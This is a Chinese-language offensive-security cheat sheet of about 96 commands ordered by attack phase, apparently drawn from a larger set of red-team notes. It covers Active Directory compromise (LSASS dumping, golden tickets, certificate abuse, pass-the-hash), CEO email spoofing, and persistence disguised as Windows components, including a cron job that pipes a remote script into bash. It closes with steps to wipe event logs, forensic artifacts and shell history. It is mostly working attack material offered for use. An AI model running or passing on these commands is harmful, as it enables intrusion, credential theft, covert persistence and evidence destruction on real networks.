# CHEATSHEET — 一页纸速查（96 条，全部摘自本域卡）

> 每条 = 命令 + 来源卡 §小节。`[X]` 是占位符，替换成目标值再跑。
> 卡别名见 [ROUTING.md](ROUTING.md) 第 0 节。

## 侦察

```bash
subfinder -d t.com -all -silent | httpx -silent -title -tech-detect -favicon -jarm -json -o h.json   # VH §附录一页速查
naabu -host t.com -top-ports 1000 -silent | nmap -sV -Pn -iL - --open -oA n                          # VH §附录一页速查
sudo masscan -iL "$ROOT/recon/ranges.txt" -p1-65535 --rate 5000 -oL "$ROOT/recon/s0.txt"             # EN §8
nmap -iL "$ROOT/recon/alive.txt" -sT -Pn -n --top-ports 200 --open --min-rate 800 --max-retries 1 -oX "$ROOT/recon/s1.xml"   # EN §8
nuclei -l live.txt -tags tech,exposure,misconfig -severity info,low,medium,high,critical -o nuclei.tech.txt                   # VH §1
katana -u https://t.com -jc -d 4 -o k.txt; echo t.com | waybackurls | grep '=' >> k.txt              # VH §附录一页速查
arjun -u https://t.com/api/x -m GET,POST; x8 -u 'https://t.com/api?q=1' -w params.txt               # VH §附录一页速查
feroxbuster -u https://target.com -w /wordlists/dir-large.txt -x php,js,json,bak -d 3 -t 50         # VH §20
nxc smb [DC] -u '' -p ''                                                                            # IP §0.2
enum4linux-ng -A [DC] -oY /tmp/e4l-null.yaml                                                        # AD §1.4
bloodhound-python -u '[USER]' -p '[PASS]' -d [DOM] -ns [DC] -dc [DC].corp.local -c All --zip -op /tmp/bh/   # AD §1.1
certipy find -u '[USER]@[DOM]' -p '[PASS]' -dc-ip [DC] -vulnerable -stdout                          # AD §附：一页速查
nmap -p445 --script smb2-security-mode 10.0.0.0/24 -oG smb-signing.txt                              # IP §4.1
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/                           # CC §1
kubectl auth can-i --list                                                                           # CC §15
```

## 立足

```bash
whoami /priv                                                                                        # CL §0
nxc smb [TGT] -u user -p 'pass'                                                                     # CL §0
lsassy -d [DOM] -u user -p 'pass' [TGT]                                                             # CL §1.5
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 672 C:\Windows\Temp\lsass.dmp full            # CL §1.1
secretsdump.py -just-dc-ntlm '[DOM]/[USER]:[PASS]'@[DC]                                             # AD §6.1
hashcat -m 1000 ntlm.txt rockyou.txt -O -w 4                                                        # CL §5.1
kerbrute userenum -d [DOM] --dc [DC] users.txt                                                      # CL §5.2
nxc smb 10.10.10.0/24 -u users.txt -p 'Spring2026!' --continue-on-success                            # CL §5.2
PrintSpoofer.exe -i -c cmd                                                                          # CL §1.12
find / -name "wp-config.php" -o -name ".env" -o -name "config.php" 2>/dev/null | head -50            # CL §4.3
curl -sI http://ca.[DOM]/certsrv/ | head -5                                                         # IP §0.2
redis-cli -h [TGT] --no-auth-warning info server | head -5                                          # DB §〇
id; cat /proc/1/comm; ls /proc/1/root                                                               # CC §17
swaks --to victim@[DOM] --from ceo@[DOM] --h-From '"CEO Name" <ceo@[DOM]>' --h-Reply-To 'ceo@[DOM]' --server [ATT] --port 25 --body "..." --header-X-Mailer 'Microsoft Exchange'   # ES §2.13
```

## 提权

```bash
nxc ldap [DC] -u '[USER]' -p '[PASS]' -M adcs                                                       # AD §5.0
certipy req -u '[USER]@[DOM]' -p '[PASS]' -ca '[CA]' -template '[VULN-TEMPLATE]' -upn 'administrator@[DOM]' -dc-ip [DC]   # AD §5.1
certipy req -u '[USER]@[DOM]' -p '[PASS]' -ca '[CA]' -template 'SubCA' -upn 'administrator@[DOM]' -dc-ip [DC]             # AD §5.6
certipy req -u '[USER]@[DOM]' -p '[PASS]' -ca '[CA]' -retrieve [REQ-ID] -dc-ip [DC]                 # AD §5.6
certipy auth -pfx administrator.pfx -dc-ip [DC] -domain [DOM]                                       # AD §5.8
GetUserSPNs.py [DOM]/[USER]:'[PASS]' -dc-ip [DC] -request -outputfile /tmp/kerb.txt                 # AD §2.1
ticketer.py -nthash [KRBTGT_NTLM] -domain [DOM] -domain-sid [SID] -groups 512,513,518,519,520 -user-id 500 -duration 10 Administrator   # AD §2.4
dacledit.py -action read -target-dn 'DC=corp,DC=local' -dc-ip [DC] '[DOM]/[USER]:[PASS]'            # AD §附：一页速查
secretsdump.py -k -no-pass [DC].[DOM]                                                               # AD §6.1
GodPotato.exe -cmd "cmd /c whoami"                                                                  # CL §1.12
SELECT sys_eval('id; uname -a; hostname');                                                          # DB §1
CREATE TABLE o (l text); COPY o FROM PROGRAM 'id; uname -a; cat /etc/passwd'; SELECT * FROM o;       # DB §13
nsenter --target 1 --mount --uts --ipc --net --pid -- sh -c 'id; hostname; ls /etc/kubernetes'      # CC §17
capsh --print | grep -o 'cap_sys_admin'                                                             # CC §17
```

## 横向

```bash
psexec.py [DOM]/user:'pass'@[TGT]                                                                   # CL §3.1
wmiexec.py -hashes :[NTLM] [DOM]/user@[TGT] "whoami /all"                                           # CL §3.2
smbexec.py [DOM]/user:'pass'@[TGT]                                                                  # CL §3.3
atexec.py [DOM]/user:'pass'@[TGT] "whoami"                                                          # CL §3.4
evil-winrm -i [TGT] -u user -H [NTLM]                                                               # CL §3.5
dcomexec.py -object MMC20 [DOM]/user:'pass'@[TGT]                                                   # CL §3.7
nxc smb [TGT] -u user -H [NTLM]                                                                     # CL §3.8
.\Rubeus.exe dump /luid:0x3e7 /service:krbtgt /nowrap                                               # AD §7.2
.\Rubeus.exe ptt /ticket:doIFxjCC...                                                                # AD §7.2
nxc smb 10.10.10.0/24 -u Administrator -H '[NTLM]' --continue-on-success                            # AD §7.1
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f   # CL §3.6
sudo ntlmrelayx.py -6 -t ldaps://dc.[DOM] -wh wpad.[DOM] -l /tmp/loot -smb2support --delegate-access         # IP §1.6
proxychains4 -q nxc smb 10.10.10.0/24 -u user -p pass                                               # CL §4.4
chisel client --fingerprint [CHISEL_FP] https://[VPS_IP]:443 R:socks                                 # C2 §2.3
sudo ip route add 10.10.10.0/24 dev ligolo                                                          # C2 §4.1
```

## 持久化

```bash
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "WindowsDriverHost" /t REG_SZ /d "C:\ProgramData\Microsoft\DriverStore\wdh.exe" /f   # PW §1
sc create WinDriverHost binPath= "C:\ProgramData\Microsoft\DriverStore\wdh.exe" type= own start= delayed-auto error= normal DisplayName= "Windows Driver Host" obj= "LocalSystem" password= ""   # PK §1
reg add "HKLM\SYSTEM\CurrentControlSet\Services\WinDeviceSvc\Parameters" /v ServiceDll /t REG_EXPAND_SZ /d "C:\ProgramData\Microsoft\DeviceSvc\devhost.dll" /f   # PK §3
schtasks /create /tn "\Microsoft\Windows\DeviceSync\DevSync" /tr "C:\ProgramData\Microsoft\DeviceSync\ds.exe" /sc ONLOGON /ru SYSTEM /rl HIGHEST /f              # PK §4
PS> $f=Set-WmiInstance -Namespace $ns -Class __EventFilter -Arguments @{Name="WinDeviceSyncFilter";EventNamespace="root\cimv2";QueryLanguage="WQL";Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"}   # PK §5
reg add "HKCU\Software\Classes\CLSID\{BCDE0395-E52F-467C-8E3D-C4579291692E}\InprocServer32" /ve /t REG_SZ /d "C:\Users\%USERNAME%\AppData\Local\Microsoft\MMDevApi.dll" /f   # PK §10
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe" /v Debugger /t REG_SZ /d "C:\Windows\System32\cmd.exe" /f      # PK §12
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Notify\WLNotify" /v DllName /t REG_EXPAND_SZ /d "C:\Windows\System32\wlnotify.dll" /f          # PK §13
(crontab -l 2>/dev/null; echo '*/5 * * * * /bin/bash -c "curl -fsS http://10.10.14.7/a.sh | bash" >/dev/null 2>&1') | crontab -   # PL §1.1
cat > /etc/systemd/system/dhcp-helper.service <<'EOF' ... EOF; systemctl daemon-reload && systemctl enable --now dhcp-helper.service   # PL §2.1
echo /usr/lib/libhide.so > /etc/ld.so.preload && chattr +i /etc/ld.so.preload                       # PL §3
cat > /usr/local/sbin/.pamhook <<'EOF' ... EOF   # 配 /etc/pam.d/sshd 的 pam_exec.so 行                      # PL §4.1
echo "ssh-ed25519 AAAAC3Nza... attacker@kali" >> /home/user/.ssh/authorized_keys                    # PL §5.1
cat > /etc/xinetd.d/telnet-backdoor <<'EOF' ... EOF; systemctl enable --now xinetd && systemctl restart xinetd   # PL §9
aws iam create-access-key --user-name svc-backup-agent                                              # CC §11
```

## 清场

```bash
wevtutil el                                                                                         # AF §1.1
wevtutil cl Security                                                                                # AF §1.1
wevtutil qe Security /q:"*[System[(EventID=4624)]]" /f:text /c:20 /rd:true                          # AF §2.1
wevtutil sl Security /ms:1048576                                                                    # AF §2.3
wevtutil sl "Microsoft-Windows-PowerShell/Operational" /e:false                                     # AF §3.2
reg add "HKLM\SYSTEM\CurrentControlSet\Services\EventLog" /v Start /t REG_DWORD /d 4 /f              # AF §3
psexec -s -i -d cmd.exe /c "del /f /q C:\Windows\Prefetch\*.pf"                                     # AF §6
del /f /q C:\Windows\AppCompat\Programs\Amcache.hve                                                 # AF §7.1
del /f /q C:\Windows\System32\sru\SRUDB.dat                                                          # AF §8
fsutil usn deletejournal /d /n C:                                                                   # AF §9
del /f /q "%APPDATA%\Microsoft\Windows\Recent\*"                                                     # AF §11
del /f /q "%APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"                # AF §12.1
cipher /w:C:                                                                                        # AF §14
sdelete64.exe -accepteula -p 3 C:\Windows\Temp\payload.exe                                          # AF §14
sed -i '/attacker@kali/d' /home/user/.ssh/authorized_keys                                            # CL §4.1
sc.exe delete PSEXESVC                                                                              # CL §3.1
```

## 特殊入口（边缘设备 / OT / 大型机 / 打印 / VoIP / IoT）

```bash
printf '\x1b%-12345X@PJL INFO ID\r\n@PJL INFO STATUS\r\n\x1b%-12345X\r\n' | nc -w 3 10.0.0.20 9100   # VP §10
@PJL FSDIRLIST NAME="0:\" ENTRY=1 COUNT=200                                                          # VP §11
nmap -p 23 --script tn3270-screen <ip>                                                               # LP §1
nmap -p 23 --script vtam-enum <ip>                                                                   # LP §1
svmap -p5060,5061,5080,8060 --fp 10.0.0.0/24                                                        # VP §1
svwar -e100-999 -m REGISTER udp://10.0.0.10:5060                                                    # VP §2
nmap -sU -p 623 --script ipmi-version,ipmi-brute --script-args userdb=users.txt,passdb=pass.txt 10.0.0.0/24 -oA ipmi-scan   # HF §3.5
nmap -Pn -p 554 --script rtsp-url-brute 10.0.0.5                                                    # HF §6.1
nmap -p502 --script modbus-discover --script-args='modbus-discover.aggressive=true' 10.0.0.10        # OT §1.4
curl -s http://[t]:11434/api/tags | jq -r '.models[].name'; curl -s http://[t]:11434/api/version     # AI §29
hcxdumptool -i wlan0mon -o dump.pcapng --enable_status=1                                             # ES §5.23
```

## 从卡片直接取的"下一步"判据

| 你刚跑完 | 判什么 | 判完去哪 |
|---|---|---|
| `nmap -p445 --script smb2-security-mode` | 出现 `not required` 的机器才是中继落点 | IP `§2.3` 中继到 SMB |
| `certipy find -vulnerable` | 有 ESC 编号且 `Enabled` | AD `§5.1`–`§5.7` 对应小节 |
| `nxc smb --pass-pol` | `Lockout threshold: None` 才敢喷洒 | CL `§5.2` |
| `nxc ldap -M maq` | `MachineAccountQuota > 0` | IP `§2.7` mitm6→LDAP→RBCD |
| `kubectl auth can-i --list` | 出现 `create pods` / `escalate` | CC `§17` 逃逸 |
| `curl 169.254.169.254` 回 200 | 有 `AccessKeyId`/`Token` 字段 | CC `§7` 枚举 → `§8` 提权 |
| `wevtutil gli Security` | `retention`/`maxSize` 值 —— 决定是否值得清 | AF `§2.3` |
| `fltmc filters` | 出现第三方 minifilter 名 | CO `§9` 按 EDR 类型选手法 |
